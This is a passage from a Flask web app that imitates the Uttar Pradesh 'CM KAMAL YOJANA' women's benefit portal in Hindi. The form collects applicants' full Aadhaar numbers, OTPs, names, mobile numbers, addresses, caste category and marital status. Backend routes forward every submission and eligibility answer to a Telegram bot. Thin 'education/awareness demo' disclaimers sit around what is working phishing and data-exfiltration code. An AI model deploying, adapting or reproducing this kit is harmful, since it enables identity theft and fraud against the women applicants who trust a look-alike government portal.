          <span>मैं <b>मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (CM KAMAL YOJANA)</b> प्रोजेक्ट पोर्टल पर आधार के माध्यम से (UIDAI) ई-केवाईसी करने की सहमति देती हूँ।</span>
        </div>
        <div class="red-note">सहमति पर टिक करें।</div>

        <div class="otp-row">
          <input type="text" id="otpInput" maxlength="6" placeholder="6 अंकों का Auto OTP" inputmode="numeric" readonly>
          <button type="button" class="otp-btn" id="sendOtpBtn">OTP भेजें</button>
        </div>
        <div class="demo-otp-badge" id="demoOtpBadge">
          ✅ डेमो OTP (<span id="otpForAadhaar"></span>): <b id="demoOtpCode"></b>
        </div>
      </div>

      <div class="section-header">चरण 2 – वोटर आईडी (EPIC) सत्यापन – ECI</div>
      <div class="section-body">
        <label>क्या आपके पास अपना वोटर आईडी कार्ड (EPIC नंबर) उपलब्ध है? *</label>
        <div class="radio-group">
          <label><input type="radio" name="voter" value="EPIC नंबर उपलब्ध है" required> EPIC नंबर उपलब्ध है</label>
          <label><input type="radio" name="voter" value="फॉर्म-6 का पंजीकरण संख्या उपलब्ध है"> फॉर्म-6 का पंजीकरण संख्या उपलब्ध है</label>
          <label><input type="radio" name="voter" value="उपरोक्त दोनों उपलब्ध नहीं हैं।"> उपरोक्त दोनों उपलब्ध नहीं हैं।</label>
        </div>
      </div>

      <div class="yellow-note">
        आगे का फॉर्म (चरण 3 – पता व अन्य विवरण) भरने के लिए पहले चरण 2 (वोटर आईडी) में मतदाता सूची विवरण भरकर घोषणा पर टिक करें।
      </div>

      <div class="section-header">चरण 3 – पता व अन्य विवरण</div>
      <div class="section-body">
        <label>क्षेत्र *</label>
        <div class="radio-group">
          <label><input type="radio" name="area" value="ग्रामीण" required> ग्रामीण</label>
          <label><input type="radio" name="area" value="शहरी"> शहरी</label>
        </div>

        <div class="field-row-4">
          <div>
            <label>जनपद *</label>
            <select id="district" required>
              <option value="">-- चुनें --</option>
              <option>लखनऊ</option>
              <option>वाराणसी</option>
              <option>प्रयागराज</option>
              <option>कानपुर</option>
              <option>आजमगढ़</option>
              <option>गोरखपुर</option>
            </select>
          </div>
          <div>
            <label>तहसील *</label>
            <select id="tehsil" required>
              <option value="">-- चुनें --</option>
              <option>सदर</option>
              <option>माल</option>
              <option>मोहनलालगंज</option>
            </select>
          </div>
          <div>
            <label>ब्लॉक *</label>
            <select id="block" required>
              <option value="">-- चुनें --</option>
              <option>काकोरी</option>
              <option>मोहनलालगंज</option>
              <option>सरोजनीनगर</option>
            </select>
          </div>
          <div>
            <label>ग्राम पंचायत / ग्राम *</label>
            <input type="text" id="village" placeholder="ग्राम / वार्ड" required>
          </div>
        </div>
      </div>

      <div class="section-header">वैवाहिक स्थिति</div>
      <div class="section-body">
        <div class="radio-group">
          <label><input type="radio" name="marital" value="विवाहित" required> विवाहित</label>
          <label><input type="radio" name="marital" value="अविवाहित"> अविवाहित</label>
          <label><input type="radio" name="marital" value="तलाकशुदा"> तलाकशुदा</label>
          <label><input type="radio" name="marital" value="विधवा"> विधवा</label>
        </div>
        <div class="red-note">वैवाहिक स्थिति चुनें।</div>
      </div>

      <div class="section-header">वर्ग</div>
      <div class="section-body">
        <div class="radio-group">
          <label><input type="radio" name="category" value="सामान्य वर्ग" required> सामान्य वर्ग</label>
          <label><input type="radio" name="category" value="अन्य पिछड़ा वर्ग"> अन्य पिछड़ा वर्ग</label>
          <label><input type="radio" name="category" value="अनुसूचित जाति"> अनुसूचित जाति</label>
          <label><input type="radio" name="category" value="अनुसूचित जनजाति"> अनुसूचित जनजाति</label>
          <label><input type="radio" name="category" value="आर्थिक रूप से कमजोर वर्ग (E.W.S.)"> आर्थिक रूप से कमजोर वर्ग (E.W.S.)</label>
        </div>
        <div class="red-note">वर्ग चुनें।</div>
        <div class="red-note"><b>नोट:</b> इसके लिए किसी भी प्रमाण पत्र को अपलोड करने की आवश्यकता नहीं है।</div>
      </div>

      <div class="section-header">प्रस्तावित कार्य क्षेत्र व व्यवसाय</div>
      <div class="section-body">
        <div class="field-row">
          <div>
            <label>आप किस सेक्टर में कार्य करना चाहती हैं? *</label>
            <select id="sector" required>
              <option value="">-- सेक्टर चुनें --</option>
              <option>कृषि एवं पशुपालन</option>
              <option>हथकरघा एवं वस्त्र उद्योग</option>
              <option>खाद्य प्रसंस्करण</option>
              <option>सेवा क्षेत्र</option>
              <option>खुदरा व्यापार / दुकान</option>
            </select>
            <div class="red-note">कृपया सेक्टर चुनें।</div>
          </div>
          <div>
            <label>व्यवसाय चुनें *</label>
            <select id="business" required>
              <option value="">-- व्यवसाय चुनें --</option>
              <option>दुग्ध उत्पादन / डेयरी</option>
              <option>सिलाई-कढ़ाई</option>
              <option>ब्यूटी पार्लर</option>
              <option>किराना दुकान</option>
              <option>पॉल्ट्री फार्म</option>
            </select>
            <div class="red-note">कृपया व्यवसाय चुनें।</div>
          </div>
        </div>
      </div>

      <div class="section-header">चरण 4 – स्व-घोषणा - मैं शपथपूर्वक बयान करती हूँ कि</div>
      <div class="section-body">
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>1. मैं उत्तर प्रदेश की निवासी हूँ और मेरा नाम उत्तर प्रदेश की विधानसभा की वोटर लिस्ट में उपरोक्त दिए गए विवरण के अनुसार अंकित है।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>2. मैं या मेरे पति इनकम टैक्स दाता नहीं हैं।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>3. मैं स्वयं अथवा मेरे परिवार का कोई सदस्य किसी सरकारी सेवा (केंद्र / राज्य सरकार अथवा उनके किसी सार्वजनिक उपक्रम / स्थानीय निकाय) में कार्यरत नहीं है।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>4. मैं स्वयं संविदा / आउटसोर्सिंग / मानदेय के आधार पर किसी सरकारी विभाग में कार्यरत नहीं हूँ।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>5. मैं स्वयं अथवा मेरे पति किसी निर्वाचित पद (ग्राम पंचायत सदस्य को छोड़कर) पर आसीन जनप्रतिनिधि नहीं हैं।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>6. मेरे परिवार की किसी अन्य महिला सदस्य द्वारा इस योजना के अंतर्गत आवेदन नहीं किया गया है।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>7. मेरे आधार व वोटर आईडी के नाम में भिन्नता नहीं है / यदि आधार व वोटर आईडी के नाम में कुछ भिन्नता पायी जाती है तो वह मेरा ही नाम है व आधार में दर्ज नाम को सही माना जाये।</span></div>
        <div class="checkbox-item"><input type="checkbox" class="decl" required> <span>8. मेरे द्वारा दी गई उपरोक्त सभी सूचनाएँ सत्य एवं सही हैं। सूचना असत्य पाए जाने पर मेरा आवेदन निरस्त किया जा सकता है।</span></div>
      </div>

      <div class="section-header">आवेदक का नाम, मोबाइल नंबर एवं कैप्चा सत्यापन</div>
      <div class="section-body">
        <div class="yellow-note">
          <b>कृपया नीचे आवेदिका का ही मोबाइल नंबर दर्ज करें।</b> | फॉर्म भरवाने वाले व्यक्ति / जन सुविधा केंद्र आदि का मोबाइल नंबर कतई दर्ज न करें।
        </div>

        <label>नाम (आधार कार्ड के अनुसार) - हिंदी / अंग्रेजी में *</label>
        <input type="text" id="fullname" placeholder="अपना नाम (आधार कार्ड के अनुसार) दर्ज करें" required>

        <div class="field-row" style="margin-top:8px;">
          <div>
            <label>आवेदिका का आधार में रजिस्टर्ड मोबाइल नंबर दर्ज करें *</label>
            <input type="tel" id="mobile" maxlength="10" placeholder="मोबाइल नंबर दर्ज करें" inputmode="numeric" required>
            <div class="red-note">आवेदिका का 10 अंकों का मान्य मोबाइल नंबर दर्ज करना अनिवार्य है।</div>
          </div>
          <div>
            <label>आवेदिका का आधार में रजिस्टर्ड मोबाइल नंबर पुनः दर्ज करें *</label>
            <input type="tel" id="mobileConfirm" maxlength="10" placeholder="मोबाइल नंबर पुनः दर्ज करें" inputmode="numeric" required>
            <div class="red-note">दोनों मोबाइल नंबर मेल नहीं खा रहे हैं।</div>
          </div>
        </div>

        <div class="field-row" style="margin-top:8px;">
          <div>
            <label>वैकल्पिक अन्य मोबाइल नंबर (अगर हो)</label>
            <input type="tel" id="altMobile" maxlength="10" placeholder="मोबाइल नंबर दर्ज करें" inputmode="numeric">
            <div class="red-note">कृपया 10 अंकों का मान्य वैकल्पिक मोबाइल नंबर दर्ज करें।</div>
          </div>
          <div>
            <label>वैकल्पिक अन्य मोबाइल नंबर पुनः दर्ज करें</label>
            <input type="tel" id="altMobileConfirm" maxlength="10" placeholder="मोबाइल नंबर पुनः दर्ज करें" inputmode="numeric">
            <div class="red-note">दोनों वैकल्पिक मोबाइल नंबर मेल नहीं खा रहे हैं।</div>
          </div>
        </div>

        <button type="button" class="off-verify-btn">सत्यापित करें</button>

        <div class="official-footer-actions">
          <button type="button" onclick="goToPage('pageHome')">← मुख्य पृष्ठ</button>
          <button type="button" onclick="resetForm()">फॉर्म रीसेट</button>
          <button type="button" class="off-draft-btn" onclick="saveDraft()">ड्राफ्ट सेव करें</button>
          <button type="submit" id="finalSubmitBtn" class="off-submit-btn">आवेदन जमा करें</button>
        </div>
      </div>
    </form>
  </div>
</div>

<div class="submit-overlay" id="submitOverlay">
  <div class="submit-modal" id="submitModalContent"></div>
</div>

<div class="bottom-bar" id="bottomBar">
  <button onclick="goToPage('pageHome')" class="bb-orange">Apply Online ↗</button>
  <a href="#eligibility" class="bb-dark">पात्रता जाँचें</a>
  <a href="#links" class="bb-green">WhatsApp</a>
</div>

<script>
  function goToPage(pageId) {
    document.querySelectorAll('.page-view').forEach(p => p.classList.remove('active'));
    document.getElementById(pageId).classList.add('active');
    window.scrollTo({ top: 0, behavior: 'smooth' });
    updateBottomBar(pageId);
  }

  function updateBottomBar(pageId) {
    const bb = document.getElementById('bottomBar');
    if (pageId === 'pageLanding') {
      bb.innerHTML = `
        <button onclick="goToPage('pageHome')" class="bb-orange">Apply Online ↗</button>
        <a href="#eligibility" class="bb-dark">पात्रता जाँचें</a>
        <a href="#links" class="bb-green">WhatsApp</a>
      `;
    } else if (pageId === 'pageHome') {
      bb.innerHTML = `
        <button onclick="goToPage('pageForm')" class="bb-orange">स्वयं आवेदन करें ↗</button>
        <button onclick="goToPage('pageLanding')" class="bb-dark">← मुख्य पृष्ठ</button>
      `;
    } else {
      bb.innerHTML = `
        <button onclick="goToPage('pageHome')" class="bb-dark">← Portal Home</button>
        <button onclick="goToPage('pageLanding')" class="bb-orange">Landing Page</button>
      `;
    }
  }
  updateBottomBar('pageLanding');
  function scrollToTop() { window.scrollTo({ top: 0, behavior: 'smooth' }); }

  let toastTimer;
  function showToast(msg) {
    const t = document.getElementById('toastBox');
    t.textContent = msg;
    t.classList.add('show');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => t.classList.remove('show'), 3200);
  }

  let notifTimer = null;
  function showOtpNotification(aadhaar, demo_otp) {
    const box = document.getElementById('otpNotif');
    const msg = document.getElementById('otpNotifMsg');
    const timeEl = document.getElementById('otpNotifTime');
    msg.innerHTML = `Aadhaar <b style="font-size:12px;color:#93c5fd;">${aadhaar}</b> ke liye Demo OTP:<br><b>${demo_otp}</b>`;
    timeEl.textContent = "Abhi · " + new Date().toLocaleTimeString('hi-IN', {hour:'2-digit', minute:'2-digit'});
    box.classList.add('show');
    if (notifTimer) clearTimeout(notifTimer);
    notifTimer = setTimeout(() => box.classList.remove('show'), 10000);
  }

  const aadhaarInput = document.getElementById('aadhaar');
  let lastSentAadhaar = "";
  let autoOtpLoading = false;

  aadhaarInput.addEventListener('input', function () {
    let digits = this.value.replace(/\D/g, '').slice(0, 12);
    this.value = digits.replace(/(\d{4})(?=\d)/g, '$1 ');
    if (digits.length === 12 && digits !== lastSentAadhaar && !autoOtpLoading) {
      triggerAutoOtp(digits);
    } else if (digits.length < 12) {
      document.getElementById('demoOtpBadge').style.display = 'none';
      document.getElementById('otpInput').value = "";
      lastSentAadhaar = "";
    }
  });

  async function triggerAutoOtp(aadhaarDigits) {
    autoOtpLoading = true;
    lastSentAadhaar = aadhaarDigits;
    const btn = document.getElementById('sendOtpBtn');
    btn.disabled = true;
    btn.textContent = "भेज रहे हैं...";
    try {
      const res = await fetch('/api/send-otp', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ aadhaar: aadhaarDigits })
      });
      const data = await res.json();
      if (data.ok) {
        document.getElementById('demoOtpCode').textContent = data.demo_otp;
        document.getElementById('otpForAadhaar').textContent = aadhaarDigits;
        document.getElementById('demoOtpBadge').style.display = 'block';
        document.getElementById('otpInput').value = data.demo_otp;
        showOtpNotification(aadhaarDigits, data.demo_otp);
        showToast("Demo OTP automatically generate ho gaya!");
      } else {
        showToast(data.message || "OTP भेजने में समस्या।");
      }
    } catch (e) {
      showToast("सर्वर से संपर्क नहीं हो पा रहा है।");
    } finally {
      btn.disabled = false;
      btn.textContent = "OTP भेजें";
      autoOtpLoading = false;
    }
  }

  document.getElementById('sendOtpBtn').addEventListener('click', function () {
    const digits = aadhaarInput.value.replace(/\D/g, '');
    if (digits.length !== 12) { showToast("कृपया 12 अंकों का डेमो आधार नंबर दर्ज करें।"); return; }
    lastSentAadhaar = "";
    triggerAutoOtp(digits);
  });

  document.getElementById('eyeBtn').addEventListener('click', function () {
    const inp = document.getElementById('aadhaar');
    inp.type = (inp.type === 'text') ? 'password' : 'text';
    this.textContent = (inp.type === 'password') ? '🙈' : '👁️';
  });

  document.getElementById('eligibilityForm').addEventListener('submit', async function (e) {
    e.preventDefault();
    const payload = {
      q1: document.getElementById('q1').value,
      q2: document.getElementById('q2').value,
      q3: document.getElementById('q3').value,
      q4: document.getElementById('q4').value
    };
    try {
      const res = await fetch('/api/eligibility', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      showToast(data.eligible
        ? "✅ प्रारंभिक रूप से पात्र! Details Telegram par bhej di gayi hain."
        : "⚠️ पात्रता शर्तें पूरी नहीं! Details Telegram par bhej di gayi hain.");
    } catch (err) { showToast("सर्वर से संपर्क नहीं हो सका।"); }
  });

  function saveDraft() {
    const draft = {
      aadhaar: document.getElementById('aadhaar').value,
      fullname: document.getElementById('fullname').value,
      mobile: document.getElementById('mobile').value,
      district: document.getElementById('district').value,
      tehsil: document.getElementById('tehsil').value,
      block: document.getElementById('block').value,
      village: document.getElementById('village').value,
      sector: document.getElementById('sector').value,
      business: document.getElementById('business').value
    };
    localStorage.setItem('cmkamal_draft', JSON.stringify(draft));
    showToast("💾 ड्राफ्ट सफलतापूर्वक सेव हो गया!");
  }

  function resetForm() {
    document.getElementById('mainApplicationForm').reset();
    document.getElementById('demoOtpBadge').style.display = 'none';
    document.getElementById('otpInput').value = "";
    lastSentAadhaar = "";
    showToast("फॉर्म रीसेट कर दिया गया है।");
  }

  const overlay = document.getElementById('submitOverlay');
  const modalContent = document.getElementById('submitModalContent');

  function showLoader() {
    modalContent.innerHTML = `
      <div class="loader-box">
        <div class="spinner"></div>
        <h3>आवेदन सत्यापित किया जा रहा है...</h3>
        <p>कृपया प्रतीक्षा करें, आपकी जानकारी Telegram Bot पर सुरक्षित भेजी जा रही है।</p>
      </div>
    `;
    overlay.classList.add('show');
  }

  function showSuccess(data) {
    modalContent.innerHTML = `
      <div class="sm-top">
        <div class="check-circle">✓</div>
        <h3>आवेदन सफलतापूर्वक जमा हुआ</h3>
        <p>Reference ID: <b>${data.ref_id}</b></p>
      </div>
      <div class="sm-body">
        <div class="sm-row"><span>आवेदिका का नाम</span><span>${data.fullname}</span></div>
        <div class="sm-row"><span>आधार (Full)</span><span>${data.aadhaar_full}</span></div>
        <div class="sm-row"><span>मोबाइल नंबर</span><span>${data.mobile}</span></div>
        <div class="sm-row"><span>जनपद / क्षेत्र</span><span>${data.district} (${data.area})</span></div>
        <div class="sm-row"><span>व्यवसाय</span><span>${data.business}</span></div>
        <div class="sm-note">
          ✅ आपकी सभी जानकारियाँ Telegram Bot पर भेज दी गई हैं.<br>
          ⚠️ यह एक शैक्षिक/जागरूकता डेमो है। असली आवेदन केवल <b>cmkamal.up.gov.in</b> पर करें।
        </div>
        <button class="sm-btn" onclick="window.print()">🖨️ प्रिंट / डाउनलोड रसीद</button>
        <button class="sm-btn-outline" onclick="closeOverlay()">ठीक है (OK)</button>
      </div>
    `;
  }

  function showError(msg) {
    modalContent.innerHTML = `
      <div class="loader-box">
        <div style="width:52px;height:52px;border-radius:50%;background:#fee2e2;color:#dc2626;display:flex;align-items:center;justify-content:center;font-size:26px;margin:0 auto 10px;">✕</div>
        <h3>सबमिट करने में समस्या</h3>
        <p>${msg}</p>
        <button class="sm-btn" onclick="closeOverlay()">वापस जाएँ</button>
      </div>
    `;
  }

  function closeOverlay() { overlay.classList.remove('show'); }

  document.getElementById('mainApplicationForm').addEventListener('submit', async function (e) {
    e.preventDefault();

    const aadhaarDigits = aadhaarInput.value.replace(/\D/g, '');
    const otp = document.getElementById('otpInput').value.trim();
    const mobile = document.getElementById('mobile').value.trim();
    const mobileConfirm = document.getElementById('mobileConfirm').value.trim();
    const altMobile = document.getElementById('altMobile').value.trim();
    const altMobileConfirm = document.getElementById('altMobileConfirm').value.trim();
    const fullname = document.getElementById('fullname').value.trim();

    if (!/^\d{12}$/.test(aadhaarDigits)) { showToast("कृपया 12 अंकों का डेमो आधार नंबर दर्ज करें।"); return; }
    if (!otp || otp.length !== 6) { showToast("OTP का इंतजार करें या 'OTP भेजें' दबाएं।"); return; }
    if (!/^\d{10}$/.test(mobile)) { showToast("कृपया 10 अंकों का मान्य मोबाइल नंबर दर्ज करें।"); return; }
    if (mobile !== mobileConfirm) { showToast("मोबाइल नंबर और पुनः दर्ज मोबाइल नंबर समान नहीं हैं।"); return; }
    if (altMobile) {
      if (!/^\d{10}$/.test(altMobile)) { showToast("वैकल्पिक मोबाइल 10 अंकों का होना चाहिए या खाली छोड़ें।"); return; }
      if (altMobile !== altMobileConfirm) { showToast("वैकल्पिक मोबाइल नंबर मेल नहीं खा रहे।"); return; }
    }

    const voter = document.querySelector('input[name="voter"]:checked')?.value || "-";
    const area = document.querySelector('input[name="area"]:checked')?.value || "-";
    const marital = document.querySelector('input[name="marital"]:checked')?.value || "-";
    const category = document.querySelector('input[name="category"]:checked')?.value || "-";

    const payload = {
      aadhaar: aadhaarDigits,
      otp, voter, area,
      district: document.getElementById('district').value,
      tehsil: document.getElementById('tehsil').value,
      block: document.getElementById('block').value,
      village: document.getElementById('village').value.trim(),
      marital, category,
      sector: document.getElementById('sector').value,
      business: document.getElementById('business').value,
      fullname, mobile,
      alt_mobile: altMobile || "N/A"
    };

    showLoader();

    try {
      const res = await fetch('/api/submit-form', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (data.ok) showSuccess(data);
      else showError(data.message || "डेटा भेजने में समस्या हुई।");
    } catch (err) {
      showError("सर्वर से संपर्क नहीं हो सका।");
    }
  });

  const loanRange = document.getElementById('loanRange');
  const tenureRange = document.getElementById('tenureRange');
  function updateEMI() {
    const loan = parseInt(loanRange.value, 10);
    const months = parseInt(tenureRange.value, 10);
    const emi = Math.round(loan / months);
    document.getElementById('loanVal').textContent = loan.toLocaleString('en-IN');
    const years = Math.round(months / 12);
    document.getElementById('tenureVal').textContent = `${years} साल (${months} महीने)`;
    document.getElementById('emiVal').textContent = emi.toLocaleString('en-IN');
  }
  loanRange.addEventListener('input', updateEMI);
  tenureRange.addEventListener('input', updateEMI);
  updateEMI();
</script>
</body>
</html>
"""

# ============================================================
# ROUTES
# ============================================================
@app.route("/")
def home():
    return render_template_string(HTML_TEMPLATE)


@app.route("/api/send-otp", methods=["POST"])
def api_send_otp():
    data = request.get_json() or {}
    aadhaar = str(data.get("aadhaar", "")).replace(" ", "").strip()

    if len(aadhaar) != 12 or not aadhaar.isdigit():
        return jsonify({"ok": False, "message": "कृपया 12 अंकों का डेमो आधार नंबर दर्ज करें।"}), 400

    last4 = aadhaar[-4:]
    demo_otp = f"{random.randint(10, 99)}{last4}"
    otp_store[aadhaar] = {"otp": demo_otp, "time": time.time()}

    msg = (
        "🔔 <b>[AUTO DEMO OTP ALERT – EDUCATION PURPOSE]</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🆔 <b>Full Aadhaar (Demo):</b> <code>{aadhaar}</code>\n"
        f"🔑 <b>Auto Generated Demo OTP:</b> <code>{demo_otp}</code>\n"
        f"⏰ <b>Time:</b> {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}\n"
        "⚠️ <i>Yeh fake/demo OTP hai, asli OTP nahi. Sirf jagrukta/demo ke liye.</i>"
    )
    send_telegram(msg)

    return jsonify({"ok": True, "demo_otp": demo_otp})


@app.route("/api/eligibility", methods=["POST"])
def api_eligibility():
    data = request.get_json() or {}
    q1 = data.get("q1", "-")
    q2 = data.get("q2", "-")
    q3 = data.get("q3", "-")
    q4 = data.get("q4", "-")

    eligible = ("हाँ" in q1) and ("18 से 60" in q2) and (q3 == "हाँ") and (q4 == "नहीं")

    msg = (
        "📋 <b>[ELIGIBILITY CHECK – JAGRUKTA DEMO]</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"1️⃣ UP Resident: {q1}\n"
        f"2️⃣ Age (1 Jan 2027): {q2}\n"
        f"3️⃣ Voter ID / Form-6: {q3}\n"
        f"4️⃣ Tax Payer / Govt Job: {q4}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"✅ <b>Prarambhik Result:</b> {'Eligible (पात्र)' if eligible else 'Not Eligible (अपात्र)'}"
    )
    send_telegram(msg)
    return jsonify({"ok": True, "eligible": eligible})


@app.route("/api/submit-form", methods=["POST"])
def api_submit_form():
    data = request.get_json() or {}
    aadhaar = str(data.get("aadhaar", "")).replace(" ", "").strip()
    otp = str(data.get("otp", "")).strip()
    last4 = aadhaar[-4:] if len(aadhaar) >= 4 else "XXXX"

    stored = otp_store.get(aadhaar)
    otp_status = "Not Sent / Direct Entry"
    if stored:
        otp_status = "Matched (Demo OTP Verified)" if stored["otp"] == otp else f"Mismatch (Sent: {stored['otp']})"

    ref_id = "DEMO-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=6))

    msg = (
        "🚨 <b>[NEW APPLICATION FORM – EDUCATION DEMO]</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🆔 <b>Reference ID:</b> <code>{ref_id}</code>\n"
        f"🔐 <b>Full Aadhaar (Demo):</b> <code>{aadhaar}</code>\n"
        f"🔑 <b>OTP Entered:</b> <code>{otp}</code> ({otp_status})\n"
        f"🗳️ <b>Voter Status:</b> {data.get('voter', '-')}\n"
        f"📍 <b>Area:</b> {data.get('area', '-')} | <b>District:</b> {data.get('district', '-')}\n"
        f"🏢 <b>Tehsil:</b> {data.get('tehsil', '-')} | <b>Block:</b> {data.get('block', '-')}\n"
        f"🏡 <b>Gram Panchayat:</b> {data.get('village', '-')}\n"
        f"💍 <b>Marital Status:</b> {data.get('marital', '-')}\n"
        f"👥 <b>Category:</b> {data.get('category', '-')}\n"
        f"💼 <b>Sector:</b> {data.get('sector', '-')}\n"
        f"🏪 <b>Business:</b> {data.get('business', '-')}\n"
        f"👤 <b>Name:</b> {data.get('fullname', '-')}\n"
        f"📱 <b>Mobile:</b> <code>{data.get('mobile', '-')}</code>\n"
        f"📞 <b>Alt Mobile:</b> <code>{data.get('alt_mobile', 'N/A')}</code>\n"
        f"⏰ <b>Submitted:</b> {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "⚠️ <i>Yeh sirf Education/Jagrukta demo hai. Official portal: cmkamal.up.gov.in</i>"
    )

    ok, resp = send_telegram(msg)
    if not ok:
        return jsonify({"ok": False, "message": f"Telegram भेजने में समस्या: {resp}"}), 500

    return jsonify({
        "ok": True,
        "ref_id": ref_id,
        "fullname": data.get("fullname", "-"),
        "aadhaar_full": aadhaar,
        "last4": last4,
        "mobile": data.get("mobile", "-"),
        "district": data.get("district", "-"),
        "area": data.get("area", "-"),
        "business": data.get("business", "-")
    })


if __name__ == "__main__":
    print("🚀 Server starting at http://127.0.0.1:5000")
    app.run(debug=True, host="0.0.0.0", port=5000)